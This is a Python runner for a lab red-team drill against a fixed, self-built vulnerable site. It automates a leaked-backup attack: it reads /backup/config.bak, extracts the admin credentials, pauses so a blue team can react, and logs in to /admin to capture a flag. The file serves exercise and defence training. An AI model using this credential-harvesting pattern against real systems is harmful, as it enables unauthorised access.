"""紅隊演練：固定的三步驟，只打靶機二（自建弱點網站）。不是 ARTEX，也不使用 AI。

目標寫死在這裡，工作檔不能指定目標。工作經共享資料夾 /jobs 交換，和其他執行器相同：
pending/<id>.json → running/<id>.json（進度）→ done/<id>.json（結果）。
"""
import base64
import json
import os
import re
import time
import urllib.error
import urllib.request

JOBS = os.getenv("RANGE_JOBS", "/jobs")
TARGET = os.getenv("RANGE_TARGET", "http://10.77.0.22:8080")
REACT_S = int(os.getenv("RANGE_REACT_S", "30"))      # 拿到帳密後停多久再登入，讓藍隊有機會反應
JOB = re.compile(r"^[0-9a-f]{16}\.json$")


def get(path, headers=None):
    try:
        with urllib.request.urlopen(urllib.request.Request(TARGET + path, headers=headers or {}), timeout=5) as r:
            return r.status, r.read(4096).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except OSError as e:
        return 0, type(e).__name__


def write(path, obj):
    with open(path + ".tmp", "w", encoding="utf-8") as f:
        json.dump(obj, f, ensure_ascii=False)
    os.replace(path + ".tmp", path)


def beat(busy=False):
    write(f"{JOBS}/status.json", {"ts": time.time(), "busy": busy})


def drill(jid):
    steps = []

    def step(key, code, ok):
        steps.append({"key": key, "code": code, "ok": ok, "ts": time.time()})
        write(f"{JOBS}/running/{jid}.json", {"status": "running", "steps": steps})
        beat(True)

    def done(outcome):
        return {"status": "done", "steps": steps, "outcome": outcome}

    code, body = get("/robots.txt")
    step("recon", code, code == 200)
    if code != 200:
        return done("blocked" if code == 403 else "error")
    code, body = get("/backup/config.bak")
    m = re.search(r"admin_user=(\S+)\s+admin_password=(\S+)", body)
    step("leak", code, bool(m))
    if not m:
        return done("blocked" if code == 403 else "error")
    end, cut = time.time() + REACT_S, False
    while time.time() < end and not cut:
        time.sleep(2)
        cut = get("/")[0] == 403
        beat(True)
    step("wait", 403 if cut else 200, not cut)
    cred = base64.b64encode(f"{m[1]}:{m[2]}".encode()).decode()
    code, body = get("/admin", {"Authorization": f"Basic {cred}"})
    won = code == 200 and "FLAG{" in body
    step("login", code, won)
    return done("breached" if won else "blocked" if code == 403 else "error")


def main():
    for d in ("pending", "running", "done"):
        os.makedirs(f"{JOBS}/{d}", exist_ok=True)
    for f in os.listdir(f"{JOBS}/running"):              # 上次做到一半就停掉的
        os.remove(f"{JOBS}/running/{f}")
    while True:
        beat()
        for name in sorted(os.listdir(f"{JOBS}/pending")):
            if not JOB.match(name):
                continue
            os.remove(f"{JOBS}/pending/{name}")
            try:
                res = drill(name[:-5])
            except Exception as e:  # noqa: BLE001
                res = {"status": "done", "steps": [], "outcome": "error", "detail": type(e).__name__}
            write(f"{JOBS}/done/{name}", res)
            try:
                os.remove(f"{JOBS}/running/{name}")
            except OSError:
                pass
        time.sleep(1)


if __name__ == "__main__":
    main()
